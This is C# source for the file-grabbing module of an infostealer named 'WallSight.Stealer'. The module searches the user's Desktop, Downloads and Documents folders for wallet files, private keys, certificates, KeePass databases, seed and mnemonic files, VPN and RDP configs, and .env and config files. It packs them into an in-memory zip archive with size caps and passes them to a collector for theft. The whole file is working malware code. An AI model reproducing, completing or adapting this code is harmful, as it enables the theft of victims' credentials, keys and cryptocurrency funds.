using System.IO.Compression;

namespace WallSight.Stealer.Core;

public static class FileGrabber
{
    private static readonly string[] Extensions =
    {
        ".txt",
        ".log",
        ".cfg",
        ".conf",
        ".config",
        ".ini",
        ".toml",
        ".yaml",
        ".yml",
        ".xml",
        ".json",
        ".env",
        ".ps1",
        ".bat",
        ".cmd",
        ".vbs",
        ".sh",
        ".reg",
        ".wallet",
        ".key",
        ".pem",
        ".vault",
        ".keystore",
        ".kdbx",
        ".p12",
        ".pfx",
        ".cer",
        ".crt",
        ".ovpn",
        ".rdp",
        ".mnemonic",
        ".seed",
        ".sqlite",
        ".db",
        ".sqlite3",
    };

    private static readonly string[] TargetFolders =
    {
        Environment.GetFolderPath(Environment.SpecialFolder.Desktop),
        Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), "Downloads"),
        Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments),
    };

    private static readonly string[] ExcludedFolderPrefixes = { "zapret" };

    private static readonly string[] ExcludedFilePrefixes = { "general" };

    private const long MaxArchiveBytes = 10 * 1024 * 1024; // 10 MiB весь архив
    private const long MaxFileSizeBytes = 2 * 1024 * 1024; // 2 MiB один файл

    public static void Extract()
    {
        try
        {
            var candidates = CollectCandidates();
            if (candidates.Count == 0)
                return;

            // Сначала мелкие, чтобы влезло больше
            candidates.Sort((a, b) => a.Length.CompareTo(b.Length));

            using var ms = new MemoryStream();
            using (var archive = new ZipArchive(ms, ZipArchiveMode.Create, true))
            {
                var usedNames = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
                int addedCount = 0;

                foreach (var fi in candidates)
                {
                    if (ms.Length + fi.Length > MaxArchiveBytes)
                        break;

                    if (TryAddEntry(archive, fi, usedNames))
                        addedCount++;
                }

                Collector.GrabbedFilesCount = addedCount;
            }

            if (ms.Length > 0)
                Collector.GrabbedFilesArchive = ms.ToArray();
        }
        catch (Exception ex)
        {
            Collector.GrabbedFilesErrors.Add($"FileGrabber critical: {ex.Message}");
        }
    }

    private static List<FileInfo> CollectCandidates()
    {
        var seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        var result = new List<FileInfo>();

        foreach (var folder in TargetFolders)
        {
            if (!Directory.Exists(folder))
                continue;

            foreach (var path in SafeEnumerateFiles(folder))
            {
                if (IsInsideExcludedFolder(folder, path))
                    continue;

                if (HasExcludedPrefix(Path.GetFileName(path), ExcludedFilePrefixes))
                    continue;

                // Расширение
                string ext = Path.GetExtension(path);
                if (!Extensions.Any(e => string.Equals(e, ext, StringComparison.OrdinalIgnoreCase)))
                    continue;

                if (!seen.Add(path))
                    continue;

                try
                {
                    var fi = new FileInfo(path);
                    if (!fi.Exists || fi.Length == 0 || fi.Length > MaxFileSizeBytes)
                        continue;

                    result.Add(fi);
                }
                catch (UnauthorizedAccessException) { }
                catch (IOException) { }
            }
        }

        return result;
    }

    private static IEnumerable<string> SafeEnumerateFiles(string root)
    {
        var stack = new Stack<string>();
        stack.Push(root);

        while (stack.Count > 0)
        {
            string current = stack.Pop();

            string[] files;
            try
            {
                files = Directory.GetFiles(current);
            }
            catch (UnauthorizedAccessException)
            {
                continue;
            }
            catch (IOException)
            {
                continue;
            }

            foreach (var f in files)
                yield return f;

            string[] subdirs;
            try
            {
                subdirs = Directory.GetDirectories(current);
            }
            catch (UnauthorizedAccessException)
            {
                continue;
            }
            catch (IOException)
            {
                continue;
            }

            foreach (var dir in subdirs)
            {
                string name = Path.GetFileName(dir);
                if (HasExcludedPrefix(name, ExcludedFolderPrefixes))
                    continue;

                stack.Push(dir);
            }
        }
    }

    private static bool IsInsideExcludedFolder(string root, string filePath)
    {
        string relative;
        try
        {
            relative = Path.GetRelativePath(root, filePath);
        }
        catch
        {
            return false;
        }

        var parts = relative.Split(
            [Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar],
            StringSplitOptions.RemoveEmptyEntries
        );

        for (int i = 0; i < parts.Length - 1; i++)
        {
            if (HasExcludedPrefix(parts[i], ExcludedFolderPrefixes))
                return true;
        }

        return false;
    }

    private static bool HasExcludedPrefix(string name, string[] prefixes)
    {
        if (string.IsNullOrEmpty(name))
            return false;

        foreach (var prefix in prefixes)
        {
            if (name.StartsWith(prefix, StringComparison.OrdinalIgnoreCase))
                return true;
        }

        return false;
    }

    private static bool TryAddEntry(ZipArchive archive, FileInfo fi, HashSet<string> usedNames)
    {
        try
        {
            string entryName = MakeUniqueName(fi.Name, usedNames);
            usedNames.Add(entryName);

            var entry = archive.CreateEntry(entryName, CompressionLevel.SmallestSize);
            using var entryStream = entry.Open();
            using var fileStream = new FileStream(
                fi.FullName,
                FileMode.Open,
                FileAccess.Read,
                FileShare.ReadWrite
            );
            fileStream.CopyTo(entryStream);

            return true;
        }
        catch (UnauthorizedAccessException) { }
        catch (IOException) { }
        catch (Exception ex)
        {
            Collector.GrabbedFilesErrors.Add($"FileGrabber: {ex.Message}");
        }

        return false;
    }

    private static string MakeUniqueName(string name, HashSet<string> used)
    {
        if (!used.Contains(name))
            return name;

        string stem = Path.GetFileNameWithoutExtension(name);
        string ext = Path.GetExtension(name);

        for (int i = 1; i < 10000; i++)
        {
            string candidate = $"{stem}_{i}{ext}";
            if (!used.Contains(candidate))
                return candidate;
        }

        return $"{stem}_{Guid.NewGuid():N}{ext}";
    }
}
